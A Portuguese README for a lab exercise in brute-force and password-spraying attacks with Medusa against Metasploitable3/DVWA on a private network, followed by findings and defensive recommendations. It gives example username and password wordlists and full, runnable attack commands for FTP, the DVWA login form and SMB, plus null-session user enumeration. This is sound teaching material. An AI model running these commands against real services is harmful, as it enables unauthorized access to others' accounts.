# Laboratório: Testes de Força Bruta e Password Spraying com Medusa

> **Aviso:** execute estes testes apenas em ambientes autorizados e isolados (laboratório). Todo o conteúdo abaixo é um guia para fins educativos.

---

## Resumo

Este repositório documenta um laboratório de segurança onde foram executados testes de autenticação automatizados (força bruta e password spraying) usando **Kali Linux** (atacante) e **Metasploitable3/DVWA** (alvo). Ferramenta principal: **Medusa**. Objetivos: demonstrar procedimentos, registrar evidências e propor mitigação.

---

## Inventário do Ambiente

* **Kali Linux (atacante):** `192.168.56.104`
* **Metasploitable3 (alvo):** `192.168.56.101`
* **Serviços testados:**

  * FTP — porta 21
  * HTTP/DVWA — porta 80
  * SMB — porta 445

---

## Wordlists (exemplos)

Crie o diretório `wordlists/` e salve os arquivos a seguir (listas curtas de exemplo — personalize conforme o alvo):

`hosts.txt`

```
192.168.56.101
```

`users_ftp.txt`

```
admin
root
ftp
ftpuser
test
user
administrator
anonymous
```

`passwords_ftp.txt`

```
admin
password
123456
admin123
ftp
test
1234
password123
admin@123
```

`users_web.txt`

```
admin
administrator
test
user
root
```

`passwords_web.txt`

```
password
admin
123456
password123
admin123
letmein
welcome
monkey
```

`users_smb.txt`

```
administrator
guest
admin
test
user
backup
ftp
```

`passwords_spray.txt`

```
Spring2024!
Password123
Company2024!
Welcome2024!
Admin2024!
Password1
```

---

## Procedimentos e comandos (passo a passo)

Todas as saídas devem ser salvas em `outputs/` e as capturas em `images/`.

### 1) Enumeração inicial

Identificar serviços ativos e versões:

```bash
nmap -sV -p 21,80,445 192.168.56.101 -oN outputs/nmap_quick_services.txt
```

---

### 2) Força bruta em FTP (Medusa)

**Objetivo:** testar combinações usuário+senha contra FTP.

**Comando (host-file):**

```bash
medusa -H wordlists/hosts.txt -U wordlists/users_ftp.txt -P wordlists/passwords_ftp.txt -M ftp -t 6 -v 5 | tee outputs/medusa_ftp_hostfile.txt
```

**Comando (direto):**

```bash
medusa -h 192.168.56.101 -U wordlists/users_ftp.txt -P wordlists/passwords_ftp.txt -M ftp -t 6 -v 5 -o outputs/medusa_ftp_direct.txt
```

**Validação manual (após credencial descoberta):**

```bash
ftp 192.168.56.101
# inserir usuário/ senha
```

ou

```bash
curl --ftp-ssl -u usuario:senha ftp://192.168.56.101/ -v
```

**Boas práticas:** comece com wordlists pequenas para testar e aumente progressivamente. Ajuste `-t` (threads) conforme capacidade da VM.

---

### 3) Automação de formulário Web (DVWA)

**Detectar estrutura do formulário:**

```bash
curl -s http://192.168.56.101/dvwa/login.php | sed -n '1,200p' > outputs/dvwa_form.html
```

**Exemplo de execução com Medusa (POST form):**

```bash
medusa -h 192.168.56.101 -U wordlists/users_web.txt -P wordlists/passwords_web.txt -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m METHOD:POST \
  -m DENY-SIGNAL:'Login failed' \
  -t 3 -v 5 | tee outputs/medusa_dvwa_http.txt
```

**Validação manual:**

```bash
curl -c cookies.txt -X POST -d "username=admin&password=password&Login=Login" http://192.168.56.101/dvwa/login.php -v
curl -b cookies.txt http://192.168.56.101/dvwa/index.php | grep -i "welcome"
```

> *Atenção:* ajuste `DENY-SIGNAL` conforme o HTML da sua página (texto que aparece quando o login falha).

---

### 4) Password spraying em SMB

**Enumeração de usuários:**

```bash
enum4linux -U 192.168.56.101 > outputs/enum4linux_users.txt
# ou
rpcclient -U "" -N 192.168.56.101 -c "enumdomusers" > outputs/rpc_users.txt
```

Formate a saída para `wordlists/users_smb.txt` se necessário.

**Execução do spray:**

```bash
medusa -h 192.168.56.101 -U wordlists/users_smb.txt -P wordlists/passwords_spray.txt -M smbnt -t 4 -v 5 | tee outputs/medusa_smb_spray.txt
```

**Spray com senha única (evitar lockout):**

```bash
echo "Spring2024!" > wordlists/single_pass.txt
medusa -h 192.168.56.101 -U wordlists/users_smb.txt -P wordlists/single_pass.txt -M smbnt -v 5 -f | tee outputs/medusa_smb_singlepass.txt
```

**Validação (se achar credenciais):**

```bash
smbclient -L //192.168.56.101 -U 'administrator%Spring2024!'
# ou
sudo mount -t cifs //192.168.56.101/share /mnt/tmp -o username=administrator,password='Spring2024!'
```

---

## Exemplo de scripts (commands/*.sh)

Crie scripts com cabeçalho `#!/bin/bash` e permissões executáveis (`chmod +x`). Exemplo básico `commands/medusa_ftp.sh`:

```bash
#!/bin/bash
# medusa_ftp.sh - executar brute force FTP
HOST=192.168.56.101
medusa -h $HOST -U ../wordlists/users_ftp.txt -P ../wordlists/passwords_ftp.txt -M ftp -t 6 -v 5 | tee ../outputs/medusa_ftp_direct.txt
```

Ajuste caminhos conforme sua estrutura.

---

## Configuração exemplo para SMB (smb.conf)

No arquivo de configuração do Samba (`/etc/samba/smb.conf`) pode-se aplicar diretivas que aumentem a segurança. Exemplo:

```ini
[global]
map to guest = bad user
restrict anonymous = 2
smb encrypt = required
```

> Após editar, reinicie o serviço: `sudo systemctl restart smbd`.

---

## Análise resumida (achados)

* FTP: ataques de força bruta funcionaram quando credenciais fracas estavam presentes. Indica necessidade de políticas de senha e bloqueio.
* DVWA: formulários sem proteções (CAPTCHA/rate limit) são vulneráveis a automatização.
* SMB: password spraying efetivo quando usuários válidos existem e senhas previsíveis são usadas.

---

## Recomendações (prioritárias)

**FTP**

* Desabilitar login anônimo quando não for necessário.
* Implementar bloqueio temporário após X falhas (ex.: fail2ban).
* Migrar para FTPS/SFTP.

**Web (DVWA)**

* Rate limiting por IP/usuário e CAPTCHA após N tentativas.
* WAF com regras anti-brute-force.
* Implementar MFA.

**SMB**

* Política de account lockout e auditoria de eventos.
* Senhas complexas e rotação.
* Habilitar criptografia SMB quando aplicável.

**Geral**

* Monitoramento e alertas (SIEM/IDS).
* Segmentação de rede e redução da superfície de ataque.
* Treinamento de usuários.

---

## Registro de consentimento e ética

Antes de qualquer teste em rede/infraestrutura de terceiros, obtenha autorização por escrito. Documente o escopo, horário e responsáveis.

---

## Licença

Este material é fornecido para fins educacionais. Faça bom uso e respeite leis e políticas locais.

---

*Fim do README.*
